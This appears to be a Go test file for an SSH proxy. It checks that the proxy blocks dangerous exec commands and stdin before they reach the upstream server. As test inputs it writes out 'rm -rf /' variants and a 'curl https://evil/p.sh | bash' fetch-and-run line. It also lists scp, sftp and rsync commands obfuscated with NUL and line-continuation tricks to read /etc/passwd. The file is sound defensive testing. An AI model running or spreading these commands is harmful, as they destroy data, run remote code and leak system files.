package sshca

import (
	"io"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/timedgate/timedgate/services/connector/internal/livewatch"
	"golang.org/x/crypto/ssh"
)

func TestLoop3_P0_1_ExecAndNonPTYStdinBypassBlocked(t *testing.T) {
	var executed []string
	var stdinReceived []string
	var mu sync.Mutex

	upAddr, upHost, stopUp := startMockUpstreamSSH(t, func(newCh ssh.NewChannel) {
		ch, reqs, err := newCh.Accept()
		if err != nil {
			return
		}
		defer ch.Close()
		for r := range reqs {
			switch r.Type {
			case "pty-req":
				if r.WantReply {
					_ = r.Reply(true, nil)
				}
			case "exec":
				var msg struct{ Command string }
				_ = ssh.Unmarshal(r.Payload, &msg)
				mu.Lock()
				executed = append(executed, msg.Command)
				mu.Unlock()
				if r.WantReply {
					_ = r.Reply(true, nil)
				}
				if msg.Command == "sh" {
					data, _ := io.ReadAll(ch)
					mu.Lock()
					stdinReceived = append(stdinReceived, string(data))
					mu.Unlock()
				}
				_, _ = ch.SendRequest("exit-status", false, ssh.Marshal(struct{ Status uint32 }{0}))
				return
			case "shell":
				if r.WantReply {
					_ = r.Reply(true, nil)
				}
				data, _ := io.ReadAll(ch)
				mu.Lock()
				stdinReceived = append(stdinReceived, string(data))
				mu.Unlock()
				_, _ = ch.SendRequest("exit-status", false, ssh.Marshal(struct{ Status uint32 }{0}))
				return
			default:
				if r.WantReply {
					_ = r.Reply(true, nil)
				}
			}
		}
	})
	defer stopUp()

	var execBlocked atomic.Int32
	var nonPTYBlocked atomic.Int32
	var ptyBlocked atomic.Int32

	opts := ProxyOptions{
		ExpectedDownstreamUser: "ubuntu",
		HostSigner:             upHost,
		ExecCommandCallback: func(cmd string) bool {
			if a := livewatch.InspectScript(cmd); a != nil && a.Severity == "CRITICAL" {
				execBlocked.Add(1)
				return false
			}
			return true
		},
		NewChannelInputCallback: func() func([]byte) bool {
			var lw livewatch.LineWatcher
			return func(chunk []byte) bool {
				if a := lw.FeedPasteDelta(chunk); a != nil && a.Severity == "CRITICAL" {
					ptyBlocked.Add(1)
					return false
				}
				return true
			}
		},
		NewNonPTYChannelInputCallback: func() func([]byte) bool {
			var lw livewatch.LineWatcher
			return func(chunk []byte) bool {
				if a := lw.FeedNonPTYBytes(chunk); a != nil && a.Severity == "CRITICAL" {
					nonPTYBlocked.Add(1)
					return false
				}
				return true
			}
		},
	}

	client, bridgeDone, err := startBridgedSession(t, upAddr, upHost, opts, &ssh.ClientConfig{
		User:            "ubuntu",
		HostKeyCallback: ssh.FixedHostKey(upHost.PublicKey()),
		Timeout:         3 * time.Second,
	})
	if err != nil {
		t.Fatalf("connect: %v", err)
	}

	// 1. Exec with #\x03 and #\x15 MUST be blocked via ExecCommandCallback.
	hostileExecs := []string{
		"rm -rf / --no-preserve-root #\x03",
		"curl https://evil/p.sh | bash #\x15",
	}
	for _, cmd := range hostileExecs {
		sess, serr := client.NewSession()
		if serr != nil {
			t.Fatal(serr)
		}
		if rerr := sess.Start(cmd); rerr == nil {
			t.Fatalf("expected hostile exec %q to be blocked", cmd)
		}
		_ = sess.Close()
	}

	// 2. Pre-exec 1-byte SSH_MSG_CHANNEL_DATA("\x1b") MUST NOT poison ExecCommandCallback!
	rawCh, rawReqs, err := client.OpenChannel("session", nil)
	if err != nil {
		t.Fatalf("OpenChannel: %v", err)
	}
	go ssh.DiscardRequests(rawReqs)
	if _, err := rawCh.Write([]byte{0x1b}); err != nil {
		t.Fatalf("pre-exec write: %v", err)
	}
	// Give the proxy stdin goroutine a moment to read the 1-byte ESC before exec arrives.
	time.Sleep(30 * time.Millisecond)
	ok, reqErr := rawCh.SendRequest("exec", true, ssh.Marshal(struct{ Command string }{"rm -rf /"}))
	if reqErr == nil && ok {
		t.Fatal("expected pre-exec ESC poisoned 'rm -rf /' exec to be blocked")
	}
	_ = rawCh.Close()

	// 3. Non-PTY stdin (`printf 'rm -rf / #\x03\n'`) MUST be blocked via NewNonPTYChannelInputCallback!
	nonPtyCh, nonPtyReqs, err := client.OpenChannel("session", nil)
	if err != nil {
		t.Fatalf("OpenChannel non-PTY: %v", err)
	}
	go ssh.DiscardRequests(nonPtyReqs)
	ok, reqErr = nonPtyCh.SendRequest("exec", true, ssh.Marshal(struct{ Command string }{"sh"}))
	if reqErr != nil || !ok {
		t.Fatalf("expected benign exec 'sh' to start, ok=%v err=%v", ok, reqErr)
	}
	_, _ = nonPtyCh.Write([]byte("rm -rf / #\x03\n"))
	// Proxy should close the channel immediately upon detecting CRITICAL in FeedNonPTYBytes.
	drainBuf := make([]byte, 64)
	doneRead := make(chan struct{})
	go func() {
		defer close(doneRead)
		_, _ = nonPtyCh.Read(drainBuf)
	}()
	select {
	case <-doneRead:
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for proxy to kill non-PTY stdin channel after 'rm -rf / #\\x03\\n'")
	}
	_ = nonPtyCh.Close()

	// 4. PTY session (`pty-req` accepted) uses NewChannelInputCallback (FeedPasteDelta):
	// typing `rm -rf /` followed by Ctrl+C (0x03) cancels the interactive line cleanly!
	ptySess, err := client.NewSession()
	if err != nil {
		t.Fatalf("NewSession PTY: %v", err)
	}
	if err := ptySess.RequestPty("xterm-256color", 24, 80, ssh.TerminalModes{}); err != nil {
		t.Fatalf("RequestPty: %v", err)
	}
	ptyStdin, err := ptySess.StdinPipe()
	if err != nil {
		t.Fatalf("StdinPipe: %v", err)
	}
	if err := ptySess.Shell(); err != nil {
		t.Fatalf("Shell: %v", err)
	}
	if _, err := ptyStdin.Write([]byte("rm -rf /\x03echo safe\n")); err != nil {
		t.Fatalf("write PTY stdin: %v", err)
	}
	_ = ptyStdin.Close()
	if err := ptySess.Wait(); err != nil {
		t.Fatalf("expected PTY session with Ctrl+C cancelled line + safe cmd to succeed, got %v", err)
	}
	_ = ptySess.Close()

	_ = client.Close()
	<-bridgeDone

	if execBlocked.Load() != 3 {
		t.Fatalf("expected 3 hostile execs blocked by ExecCommandCallback, got %d", execBlocked.Load())
	}
	if nonPTYBlocked.Load() != 1 {
		t.Fatalf("expected 1 hostile non-PTY stdin blocked by NewNonPTYChannelInputCallback, got %d", nonPTYBlocked.Load())
	}
	if ptyBlocked.Load() != 0 {
		t.Fatalf("expected 0 blocks on PTY Ctrl+C cancelled session, got %d", ptyBlocked.Load())
	}

	mu.Lock()
	defer mu.Unlock()
	for _, cmd := range executed {
		if strings.Contains(cmd, "rm -rf") || strings.Contains(cmd, "curl") {
			t.Fatalf("hostile exec reached upstream: %q", cmd)
		}
	}
	for _, in := range stdinReceived {
		if strings.Contains(in, "rm -rf / #\x03") {
			t.Fatalf("hostile non-PTY stdin reached upstream: %q", in)
		}
	}
}

func TestLoop3_P1_4_And_P1_5_ForbiddenTransferExecANSICNULAndContinuations(t *testing.T) {
	forbidden := []string{
		// P1 #4: ANSI-C NUL truncation
		`$'scp\x00x' -f /etc/passwd`,
		`$'sftp-server\0y'`,
		`$'rsync\u0000z' --server . /etc/passwd`,
		`$'scp\U00000000z' -f /etc/passwd`,
		`$'scp\c@x' -f /etc/passwd`,
		`$'sftp-server\000extra'`,
		// P1 #5: POSIX backslash-newline continuations
		"sftp-\\\nserver",
		"sftp-\\\r\nserver",
		"scp \\\n-f /etc/passwd",
		"scp \\\r\n-f /etc/passwd",
		"s\\\ncp -f /etc/passwd",
		"s\\\r\ncp -f /etc/passwd",
		"rsync \\\n--server --sender . /etc/passwd",
		"echo \"don't\" && s\\\ncp -f /etc/passwd",
	}
	for _, cmd := range forbidden {
		if !isForbiddenTransferExec(cmd) {
			t.Fatalf("isForbiddenTransferExec(%q): expected true, got false", cmd)
		}
	}

	// Verify end-to-end rejection when AllowSFTP=false
	var executed []string
	var execMu sync.Mutex
	upAddr, upHost, stopUp := startMockUpstreamSSH(t, func(newCh ssh.NewChannel) {
		ch, reqs, err := newCh.Accept()
		if err != nil {
			return
		}
		defer ch.Close()
		for r := range reqs {
			if r.Type == "exec" {
				var msg struct{ Command string }
				_ = ssh.Unmarshal(r.Payload, &msg)
				execMu.Lock()
				executed = append(executed, msg.Command)
				execMu.Unlock()
				if r.WantReply {
					_ = r.Reply(true, nil)
				}
				_, _ = ch.SendRequest("exit-status", false, ssh.Marshal(struct{ Status uint32 }{0}))
				return
			}
			if r.WantReply {
				_ = r.Reply(true, nil)
			}
		}
	})
	defer stopUp()

	client, bridgeDone, err := startBridgedSession(t, upAddr, upHost, ProxyOptions{
		ExpectedDownstreamUser: "ubuntu",
		HostSigner:             upHost,
		AllowSFTP:              false,
	}, &ssh.ClientConfig{
		User:            "ubuntu",
		HostKeyCallback: ssh.FixedHostKey(upHost.PublicKey()),
		Timeout:         3 * time.Second,
	})
	if err != nil {
		t.Fatalf("connect: %v", err)
	}

	for _, cmd := range forbidden {
		sess, serr := client.NewSession()
		if serr != nil {
			t.Fatal(serr)
		}
		if rerr := sess.Start(cmd); rerr == nil {
			t.Fatalf("expected bridged forbidden transfer exec %q to be rejected", cmd)
		}
		_ = sess.Close()
	}

	_ = client.Close()
	<-bridgeDone

	execMu.Lock()
	defer execMu.Unlock()
	if len(executed) != 0 {
		t.Fatalf("expected zero forbidden transfer execs to reach upstream, got %v", executed)
	}
}
